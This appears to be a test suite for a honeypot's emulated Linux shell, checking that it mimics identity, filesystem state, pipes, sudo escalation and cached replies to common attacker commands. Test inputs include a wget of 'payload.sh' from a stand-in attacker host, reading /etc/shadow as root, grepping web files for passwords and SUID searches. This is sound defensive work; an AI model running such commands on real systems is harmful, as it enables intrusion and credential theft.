"""Tests for the deterministic shell emulator."""

import pytest

from honeymind.config import PERSONA as P
from honeymind.services.shell import Shell


@pytest.fixture
def sh():
    return Shell()


class TestIdentity:
    def test_whoami_matches_persona(self, sh):
        assert sh.execute("whoami").output == P.username

    def test_hostname_matches_persona(self, sh):
        assert sh.execute("hostname").output == P.hostname

    def test_uname_is_internally_consistent(self, sh):
        out = sh.execute("uname -a").output
        assert P.hostname in out and P.kernel in out and P.arch in out

    def test_id_reports_persona_uid(self, sh):
        assert f"uid={P.uid}({P.username})" in sh.execute("id").output


class TestFilesystem:
    def test_pwd_starts_in_home(self, sh):
        assert sh.execute("pwd").output == P.home

    def test_cd_changes_directory(self, sh):
        sh.execute("cd /var/www/html")
        assert sh.execute("pwd").output == "/var/www/html"

    def test_cd_to_missing_dir_errors(self, sh):
        out = sh.execute("cd /nope").output
        assert "No such file or directory" in out

    def test_cd_dotdot_walks_up(self, sh):
        sh.execute("cd /var/www/html")
        sh.execute("cd ..")
        assert sh.execute("pwd").output == "/var/www"

    def test_cat_reads_seeded_file(self, sh):
        assert "root:x:0:0:root" in sh.execute("cat /etc/passwd").output

    def test_cat_missing_file_errors(self, sh):
        assert "No such file" in sh.execute("cat /etc/nope").output

    def test_shadow_denied_as_user(self, sh):
        assert "Permission denied" in sh.execute("cat /etc/shadow").output

    def test_ls_long_format_permissions(self, sh):
        out = sh.execute("ls -la /etc").output
        # Directory entries must render as drwx..., not a reversed triad.
        assert any(line.startswith("drwx") for line in out.splitlines())

    def test_ls_hides_dotfiles_without_a(self, sh):
        assert ".bashrc" not in sh.execute("ls").output
        assert ".bashrc" in sh.execute("ls -a").output


class TestStatefulness:
    """A honeypot that discards writes is trivially detectable."""

    def test_write_then_read_round_trips(self, sh):
        sh.execute("echo pwned > /tmp/marker")
        assert sh.execute("cat /tmp/marker").output == "pwned"

    def test_appended_content_accumulates(self, sh):
        sh.execute("echo one > /tmp/f")
        sh.execute("echo two >> /tmp/f")
        assert sh.execute("cat /tmp/f").output.splitlines() == ["one", "two"]

    def test_created_file_appears_in_ls(self, sh):
        sh.execute("touch /tmp/newfile")
        assert "newfile" in sh.execute("ls /tmp").output

    def test_removed_file_disappears(self, sh):
        sh.execute("touch /tmp/gone")
        sh.execute("rm /tmp/gone")
        assert "No such file" in sh.execute("cat /tmp/gone").output

    def test_mkdir_creates_navigable_dir(self, sh):
        sh.execute("mkdir /tmp/sub")
        sh.execute("cd /tmp/sub")
        assert sh.execute("pwd").output == "/tmp/sub"

    def test_downloaded_file_materialises(self, sh):
        """wget must leave a file behind or the next command contradicts it."""
        sh.execute("wget http://evil.tld/payload.sh")
        assert "payload.sh" in sh.execute("ls").output

    def test_chmod_x_sets_execute_bit(self, sh):
        sh.execute("touch /tmp/s.sh")
        sh.execute("chmod +x /tmp/s.sh")
        assert sh.execute("ls -l /tmp/s.sh").output.startswith("-rwx")


class TestPipesAndChaining:
    def test_pipe_to_grep(self, sh):
        out = sh.execute("cat /etc/passwd | grep root").output
        assert out.startswith("root:x:0:0")

    def test_pipe_to_wc_counts_lines(self, sh):
        assert sh.execute("cat /etc/passwd | wc -l").output.strip().isdigit()

    def test_chained_with_semicolon(self, sh):
        out = sh.execute("whoami; hostname").output.splitlines()
        assert out == [P.username, P.hostname]

    def test_and_chain_runs_both(self, sh):
        out = sh.execute("whoami && hostname").output.splitlines()
        assert out == [P.username, P.hostname]

    def test_grep_recursive_searches_directory(self, sh):
        out = sh.execute("grep -ri pass /var/www/html").output
        assert "config.php" in out


class TestPrivilegeEscalation:
    def test_sudo_su_grants_root(self, sh):
        sh.execute("sudo su")
        assert sh.execute("whoami").output == "root"

    def test_root_can_read_shadow(self, sh):
        sh.execute("sudo su")
        assert "root:$6$" in sh.execute("cat /etc/shadow").output

    def test_root_prompt_uses_hash(self, sh):
        sh.execute("sudo su")
        assert sh.state.prompt.rstrip().endswith("#")

    def test_user_prompt_uses_dollar(self, sh):
        assert sh.state.prompt.rstrip().endswith("$")

    def test_root_dir_denied_as_user(self, sh):
        assert "Permission denied" in sh.execute("ls /root").output


class TestUnknownCommands:
    def test_nonexistent_binary_is_deterministic(self, sh):
        """Never waste an LLM call on something bash itself would reject."""
        r = sh.execute("definitely_not_real")
        assert r.needs_llm is False
        assert r.output == "bash: definitely_not_real: command not found"

    def test_real_binary_with_novel_flags_escalates(self, sh):
        assert sh.execute("python3 -c 'print(1)'").needs_llm is True

    def test_exit_ends_session(self, sh):
        assert sh.execute("exit").should_exit is True


class TestCacheCoverage:
    """The cache hit rate is what keeps the LLM off the critical path."""

    def test_common_attack_commands_are_all_cached(self, sh):
        commands = [
            "whoami",
            "id",
            "pwd",
            "ls",
            "ls -la",
            "uname -a",
            "hostname",
            "cat /etc/passwd",
            "ps aux",
            "netstat -tulpn",
            "ifconfig",
            "df -h",
            "free -h",
            "uptime",
            "w",
            "last",
            "crontab -l",
            "sudo -l",
            "find / -perm -4000",
            "history",
            "env",
            "cat /etc/os-release",
            "ip addr",
            "ss -tulpn",
            "which bash",
        ]
        escalated = [c for c in commands if sh.execute(c).needs_llm]
        assert not escalated, f"should be cached: {escalated}"
